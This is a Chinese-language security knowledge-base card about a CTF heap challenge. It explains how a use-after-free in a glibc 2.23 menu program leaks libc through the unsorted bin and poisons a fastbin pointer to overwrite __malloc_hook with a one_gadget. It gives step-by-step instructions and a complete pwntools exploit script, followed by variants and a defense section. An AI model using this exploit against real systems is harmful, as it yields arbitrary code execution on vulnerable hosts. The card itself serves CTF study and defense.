---
id: binary-pwn-heap-glibc223-menu-uaf-unsorted-leak-fastbin-fd-poison-malloc-hook-onegadget
title: glibc 2.23 菜单堆 UAF：delete 不把 table[idx] 置 NULL（count-- 限额），2×0x90 free 进 unsorted bin 后 view 泄 libc+0x3c4b78（main_arena+0x58），再 UAF edit 改写已 free 0x60 块 fd 投毒到 __malloc_hook-0x23，写 one_gadget 0xf1147 后 add(6,512) 触发 malloc 拿 shell
type: scenario
domain: binary
path: binary/pwn/heap
technique: heap-menu-uaf-unsorted-leak-fastbin-fd-poison-malloc-hook-onegadget
tags:
- pwn
- heap
- glibc-2.23
- uaf
- unsorted-bin
- fastbin
- malloc-hook
- one-gadget
- ctf
- libc-leak
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1405
  verified_at: '2026-12-20T05:14:15+08:00'
  notes: 已对照原文全文与 7 张图核对：add/delete/view 反编译逻辑（delete 的 count-- 限额、free 后不置 NULL）、checksec（Full RELRO/Canary/NX/PIE）、exp 步骤与偏移（main_arena+0x58 即 libc+0x3c4b78、__malloc_hook-0x23、0x7f 伪 size 过 fastbin 校验、one_gadget 0xf1147、发送 1/6/512 触发 malloc(512)）均与原文一致；原文未明写 glibc 版本，卡内按偏移注明为推断且未设 affected_versions；已删除正文中残留的比赛名引用与题目名（PoC 题目二进制名改为 ./chall 占位，另一处比赛名引用已泛化为『经典 fastbin 伪块手法』）；dedup 仅命中自身，与 2 张 likely_duplicate 卡及 realloc 卡触发条件/步骤/PoC 明显不同，属 append_scenario 保留。
url: /docs/binary/pwn/heap/binary-pwn-heap-glibc223-menu-uaf-unsorted-leak-fastbin-fd-poison-malloc-hook-onegadget/
draft: false
kb_aliases:
- glibc 2.23 UAF 菜单题 unsorted 泄 main_arena
- fastbin fd 投毒 malloc_hook-0x23 UAF
- malloc_hook 0xf1147 one_gadget
- delete 不清指针 UAF 堆
- view 泄 unsorted bin 指针
- count-- 限额 double free 检查
- __malloc_hook-0x23 0x7f size 校验
---

## 一句话结论

在 glibc 2.23 的菜单式堆题里，delete 只做 `count--` 限额并 free 而不把 `table[index]` 清 NULL，于是 index 仍可 view/edit（UAF）：先把两个 0x90 块 free 进 unsorted bin 再 `view(0)` 读出 `main_arena` 指针（减 0x3c4b78 得 libc 基址），再申请两个 0x60 块并 free，用 `edit(3)` 往已释放块 3 的 fd 写入 `__malloc_hook-0x23`（该处 size 字节恰可读作 0x7f 过 fastbin 校验），`add(2)`/`add(5)` 把第二次 0x60 分配引到 hook 区写入 `one_gadget 0xf1147`，最后 `add(6, 512)` 触发 malloc 走 `__malloc_hook` 拿 shell。

## 原理

- 程序（amd64，Full RELRO + Canary + NX + PIE，未去掉符号）：菜单 1 add / 2 edit / 3 delete / 4 view / 5 exit。`add(index, size)` 校验 `table[index]` 为空、`(size & 0x80000000)==0 && (signed int)size <= 1024`，然后 `table[index] = malloc(size)` 并读入数据；`view(index)` 对非空 `table[index]` 执行 `printf("Your data :%s\n\n", table[index])`；`delete(index)` 检查 `table[index]` 非空后 `v1 = count--; if (v1) free(table[index]);`，**free 后不把 table[index] 置 NULL**，且全局 count 只是在耗尽前拒绝继续 free（作者称其为 double free 检查）——因此已释放的 index 仍能 `edit`/`view`，构成 UAF 读写。
- **unsorted bin 泄 libc**：0x90 请求的 chunk（0xa0）超过 fastbin 上限，free 后进 unsorted bin，其 fd/bk 指向 libc 的 `main_arena+0x58`（本文 libc 偏移 0x3c4b78）。申请两个 0x90 块都 free 后再 `view(0)`，`printf("%s")` 把已释放块的 fd 当字符串输出 6 字节，`u64(...ljust(8,'\x00'))` 即 main_arena 指针；`libc = leak - 0x3c4b78`。（作者说需申请两个 small bin 大小的块再 free 才有该回显。）
- **UAF 改 fd 做 fastbin 投毒**：0x60 请求对应 fastbin 尺寸 0x70。`add(3,0x60)`、`add(4,0x60)` 后 `remove(4); remove(3)`，fastbin 链为 3→4；此时 `edit(3, p64(addr))` 直接改写已释放 chunk 3 的 fd 为 `addr = __malloc_hook-0x23`（不依赖 double free）。下一次 0x60 分配 `add(2)` 弹出 chunk 3，fastbin 头变成 fake 块 addr；再 `add(5,0x60)` 时检查 fake 块 size 字段：`malloc_hook-0x1b = (__malloc_hook-0x23)+8` 处的字节可被解释为 0x7f，按 `(size>>4)-2` 落在与 0x70 同一 fastbin 索引，校验通过并返回 addr（用户数据从 addr+0x10 = `__malloc_hook-0x13` 开始）。
- **写 hook 与触发**：在返回的 0x60 块里写 `b'\x00'*0x13 + p64(one)`，0x13 字节后正好落在 `__malloc_hook`，one_gadget 偏移 0xf1147（libc 2.23 常见值）直接写进 hook、未加 realloc 调帧；随后 `add(6, 512)` 执行 malloc(512) 时 glibc 先调 `__malloc_hook(size, caller)` → 跳到 one_gadget 执行 `execve("/bin/sh", ...)`。
- 保护绕过：PIE 由 unsorted bin 泄露 libc 解决；Full RELRO 不能写 GOT，故改打 `__malloc_hook` 这一 libc 上的全局函数指针；Canary/NX 与本题路径无关。

## 触发条件

- 目标用 glibc 2.23（或至少保留 `__malloc_hook` 的版本，无 tcache），已知 libc 的 main_arena 偏移（本例 0x3c4b78）与 one_gadget 偏移（0xf1147）。
- 堆题存在 UAF：delete/free 后指针不置 NULL 且仍可 edit/view；本题 delete 只有 `count--` 的全局次数限额（次数够用）与 `table[idx]` 非空检查。
- 能申请到进入 unsorted bin 的尺寸（0x90）与 fastbin 尺寸（0x60）的块，并能在 free 后向已释放块写入（edit 不校验状态）。
- 有 view/show 之类的读接口可把已释放块内容按字符串打印出来。

## 利用步骤

1. `add(0,0x90,111)`、`add(1,0x90,111)`；`remove(0)`、`remove(1)` 让 0xa0 块进 unsorted bin。
2. `view(0)`，收 `Your data :` 后读 6 字节：`main_arena = u64(p.recv(6).ljust(8,'\x00'))`；`libc = main_arena - 0x3c4b78`；`malloc_hook = libc + libc.symbols['__malloc_hook']`。
3. 计算 `addr = malloc_hook - 0x23`、`one = libc + 0xf1147`。
4. `add(3,0x60,'aaaaa\n')`、`add(4,0x60,'bbbbb\n')`；`remove(4)`、`remove(3)`；`edit(3, p64(addr)+'\n')` 把已释放块 3 的 fd 改成 `__malloc_hook-0x23`。
5. `add(2,0x60,'\n')` 取回 chunk 3（fastbin 头变 fake 块）；`add(5,0x60 b'\x00'*0x13 + p64(one)+'\n')` 返回 hook 前 fake 块并把 one_gadget 写到 `__malloc_hook`。
6. 触发：`p.sendline('1')`（add）、`p.sendline('6')`（index 6）、`p.sendline('512')`（size）→ malloc(512) 调用被劫持的 `__malloc_hook` → one_gadget → shell。
7. 交互/收 flag。

## PoC

```python
from pwn import *
context.log_level = 'debug'
p = process('./chall'); elf = ELF('./chall'); libc = elf.libc   # 二进制文件名按题目实际替换

def add(index,size,data):
    p.recvuntil(">> "); p.send("1")
    p.recvuntil("index:"); p.send(str(index))
    p.recvuntil("size:");  p.send(str(size))
    p.recvuntil("data:");  p.send(str(data))
def edit(index,data):
    p.recvuntil(">> "); p.send("2")
    p.recvuntil("index:"); p.send(str(index))
    p.recvuntil("data:");  p.send(str(data))
def remove(index):
    p.recvuntil(">> "); p.sendline("3")
    p.recvuntil(":\n"); p.send(str(index))
def view(index):
    p.recvuntil(">> "); p.send("4")
    p.recvuntil(":\n"); p.sendline(str(index))

def main():
    add(0,0x90,111); add(1,0x90,111)
    remove(0); remove(1)
    view(0); p.recvuntil('Your data :')
    main_arena = u64(p.recv(6).ljust(8,'\x00'))
    libc_addr  = main_arena - 0x3c4b78       # 原文: -(0x7fd6bee35b78-0x7fd6bea71000)
    malloc_hook = libc_addr + libc.symbols['__malloc_hook']
    addr = malloc_hook - 0x23
    one  = libc_addr + 0xf1147

    add(3,0x60,'aaaaa\n'); add(4,0x60,'bbbbb\n')
    remove(4); remove(3)
    edit(3, p64(addr)+'\n')                   # UAF 改 fd
    add(2,0x60,'\n')
    add(5,0x60, b'\x00'*0x13 + p64(one)+'\n') # 写到 __malloc_hook
    p.sendline('1'); p.sendline('6'); p.sendline('512')   # malloc(512) 触发
    p.interactive()

if __name__ == '__main__':
    main()
```

## 变体与关联

- 关联既有卡 binary-pwn-heap-glibc223-uaf-fastbin-dup-malloc-hook-realloc-onegadget：同为 glibc 2.23 UAF 菜单题 → unsorted bin 泄 main_arena（0x3c4b78）→ fastbin 投毒 `__malloc_hook-0x23` → one_gadget；差异是那张卡用 `free(0);free(2);free(0)` 做 fastbin dup 再 UAF 改 fd、并写 `__malloc_hook=realloc+6` + `__realloc_hook=one_gadget(0x4527a)` 调栈帧，而本文是 UAF 直接改 fd 并直写 one_gadget 0xf1147 后用 malloc(512) 触发。
- 关联 binary-pwn-heap-glibc223-uaf-fastbin-size-extend-unsorted-leak-malloc-hook、binary-pwn-heap-chunk-extend-size-overlap-unsorted-leak-fastbin-malloc-hook 等同类「unsorted 泄 libc + fastbin 打 malloc_hook」卡；作者提到该 0x7f size 校验绕过可参考经典 fastbin 伪块手法（未展开；fastbin 伪块 size 需匹配 fastbin 索引）。
- 变体：one_gadget 栈约束不满足时改 `__malloc_hook=realloc+6` + `__realloc_hook=one_gadget`；或改打 `__free_hook=system`+`free("/bin/sh")`。
- 变体：glibc 2.27+ 有 tcache 时用 tcache poisoning 替代 fastbin 投毒。
- 版本边界：glibc ≥2.34 移除 malloc hooks，此打法失效。

## 检测与防御

- 修复根因：free 后立刻 `table[idx] = NULL` 并记录释放状态；edit/view 校验索引仍为已分配；delete 不要仅靠全局计数做保护。
- 加固：升级 glibc 到移除 hooks 的版本；开 tcache key/safe-linking；Full RELRO+PIE+Canary；关键服务用隔离分配器。
- 检测：同一索引 free 后仍被 edit/view；fastbin fd 指向 libc 数据段（`__malloc_hook` 附近）；malloc 返回地址落在 libc 数据段；进程异常 execve("/bin/sh")。
